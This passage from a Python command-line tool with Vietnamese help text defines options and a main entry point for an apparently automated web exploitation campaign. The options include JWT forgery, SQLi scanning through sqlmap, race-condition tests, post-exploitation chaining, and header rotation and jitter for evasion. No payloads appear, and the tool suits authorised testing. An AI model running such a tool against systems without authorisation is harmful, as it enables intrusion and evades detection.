        help="Chạy bộ kiểm thử logic & nghiệp vụ (JWT/CSRF/Race/Price/Mass-assignment) sau campaign.",
    )
    parser.add_argument(
        "--logic-tests",
        default="jwt,csrf,race,price,mass_assignment",
        help="Danh sách test logic, phân tách bằng dấu phẩy.",
    )
    parser.add_argument(
        "--logic-token",
        default=None,
        help="JWT hợp lệ (nếu có) để đối chiếu các biến thể giả mạo.",
    )
    parser.add_argument(
        "--logic-csrf-token",
        default=None,
        help="CSRF token hợp lệ (nếu có) để xác nhận dương tính endpoint đã kiểm tra CSRF.",
    )
    parser.add_argument(
        "--logic-concurrency",
        type=int,
        default=10,
        help="Số request đồng thời cho kiểm thử race condition.",
    )
    parser.add_argument(
        "--auth-login",
        default=None,
        help="Đường dẫn endpoint login (vd /api/v1/vulnerable/auth/login/); kèm --auth-user/--auth-pass để login trước campaign.",
    )
    parser.add_argument(
        "--auth-user",
        default=None,
        help="Tài khoản dùng để login trước campaign.",
    )
    parser.add_argument(
        "--auth-pass",
        default=None,
        help="Mật khẩu dùng để login trước campaign.",
    )
    parser.add_argument(
        "--auth-token",
        default=None,
        help="Token tĩnh (Bearer) dùng cho mọi request, không cần login.",
    )
    parser.add_argument(
        "--payload-variants",
        type=int,
        default=3,
        help="Số biến thể payload tối đa cho mỗi (endpoint, param, family) lấy từ thư viện payload (1 = chỉ baseline).",
    )
    parser.add_argument(
        "--sqlmap",
        action="store_true",
        default=False,
        help="Quét sâu các case SQLi bằng sqlmapapi daemon (cần chạy `sqlmapapi -s` trước; daemon không chạy thì chỉ cảnh báo).",
    )
    parser.add_argument(
        "--sqlmap-url",
        default="http://127.0.0.1:8775",
        help="URL của sqlmapapi daemon.",
    )
    parser.add_argument(
        "--sqlmap-max-cases",
        type=int,
        default=3,
        help="Số case SQLi tối đa gửi cho sqlmap.",
    )
    parser.add_argument(
        "--sqlmap-timeout",
        type=float,
        default=60.0,
        help="Thời gian chờ tối đa (giây) cho mỗi scan sqlmap.",
    )
    parser.add_argument(
        "--sqlmap-user",
        default=None,
        help="Username Basic auth của sqlmapapi daemon (sqlmap bản mới bắt buộc).",
    )
    parser.add_argument(
        "--sqlmap-password",
        default=None,
        help="Password Basic auth của sqlmapapi daemon.",
    )
    parser.add_argument(
        "--crawl",
        action="store_true",
        default=False,
        help="Bổ sung trinh sát bằng crawler: đi theo link cùng host để phát hiện endpoint mà OpenAPI/file surface bỏ sót.",
    )
    parser.add_argument(
        "--crawl-max-pages",
        type=int,
        default=20,
        help="Số trang tối đa crawler ghé thăm.",
    )
    parser.add_argument(
        "--crawl-max-depth",
        type=int,
        default=2,
        help="Độ sâu tối đa crawler đi theo link (0 = chỉ trang chủ).",
    )
    parser.add_argument(
        "--concurrency",
        type=int,
        default=1,
        help="Số case chạy song song (thread pool, tối đa 10; 1 = tuần tự như cũ).",
    )
    parser.add_argument(
        "--retries",
        type=int,
        default=0,
        help="Số lần gửi lại mỗi request khi lỗi mạng hoặc 429/5xx (backoff hàm mũ 0.5s→5s).",
    )
    parser.add_argument(
        "--retry-backoff",
        type=float,
        default=0.5,
        help="Độ trễ cơ sở (giây) cho retry backoff.",
    )
    parser.add_argument(
        "--resume",
        default=None,
        help="Resume run cũ: chạy tiếp chỉ các case chưa có kết quả (vd --resume a1b2c3d4e5f6).",
    )
    parser.add_argument(
        "--no-post-exploit",
        action="store_true",
        default=False,
        help="Tắt pha nối chuỗi sau khai thác (token chaining, dò ngữ cảnh SQLi, đào sâu CMD).",
    )
    parser.add_argument(
        "--list-runs",
        action="store_true",
        default=False,
        help="Liệt kê các run đã lưu trong store (artifacts/runs.db) rồi thoát.",
    )
    return parser


def main(args: list[str] | None = None) -> int:
    parser = build_arg_parser()
    parsed = parser.parse_args(args)

    if parsed.list_runs:
        store_path = Path(parsed.output).parent / "runs.db"
        store = RunStore(store_path)
        try:
            runs = store.list_runs()
        finally:
            store.close()
        if not runs:
            print(f"Chưa có run nào trong store {store_path}")
        else:
            print(f"Runs đã lưu trong {store_path}:")
            for r in runs:
                print(
                    f"  {r['run_id']}  {r['started_at']}  {r['campaign']}/{r['mode']}  "
                    f"{r['n_results']} kết quả  target={r['target_url']}"
                    + (f"  (resume từ {r['resumed_from']})" if r["resumed_from"] else "")
                )
        return 0

    try:
        run_campaign(
            mode=parsed.mode,
            campaign=parsed.campaign,
            target=parsed.target,
            max_rounds=parsed.max_rounds,
            output=parsed.output,
            dry_run=parsed.dry_run,
            surface=parsed.surface,
            model=parsed.model,
            quiet=parsed.quiet,
            chain_mode=parsed.chain,
            chain_length=parsed.chain_length,
            rotate_ua=parsed.rotate_ua,
            jitter_ms=parsed.jitter_ms,
            xff_rotate=parsed.xff_rotate,
            blind=parsed.blind,
            blind_delay=parsed.blind_delay,
            oob=parsed.oob,
            oob_timeout=parsed.oob_timeout,
            oob_dns_domain=parsed.oob_dns_domain,
            oob_dns_port=parsed.oob_dns_port,
            oob_dns_host=parsed.oob_dns_host,
            logic=parsed.logic,
            logic_tests=parsed.logic_tests,
            logic_token=parsed.logic_token,
            logic_csrf_token=parsed.logic_csrf_token,
            logic_concurrency=parsed.logic_concurrency,
            auth_login=parsed.auth_login,
            auth_user=parsed.auth_user,
            auth_pass=parsed.auth_pass,
            auth_token=parsed.auth_token,
            payload_variants=parsed.payload_variants,
            post_exploit=not parsed.no_post_exploit,
            sqlmap=parsed.sqlmap,
            sqlmap_url=parsed.sqlmap_url,
            sqlmap_max_cases=parsed.sqlmap_max_cases,
            sqlmap_timeout=parsed.sqlmap_timeout,
            sqlmap_user=parsed.sqlmap_user,
            sqlmap_password=parsed.sqlmap_password,
            crawl=parsed.crawl,
            crawl_max_pages=parsed.crawl_max_pages,
            crawl_max_depth=parsed.crawl_max_depth,
            concurrency=parsed.concurrency,
            retries=parsed.retries,
            retry_backoff=parsed.retry_backoff,
            resume=parsed.resume,
        )
        return 0
    except Exception as exc:
        logger.error("Lỗi thực thi campaign: %s", exc, exc_info=True)
        print(f"\n[!] LỖI THỰC THI CAMPAIGN: {exc}", file=sys.stderr)
        return 1


if __name__ == "__main__":
    sys.exit(main())
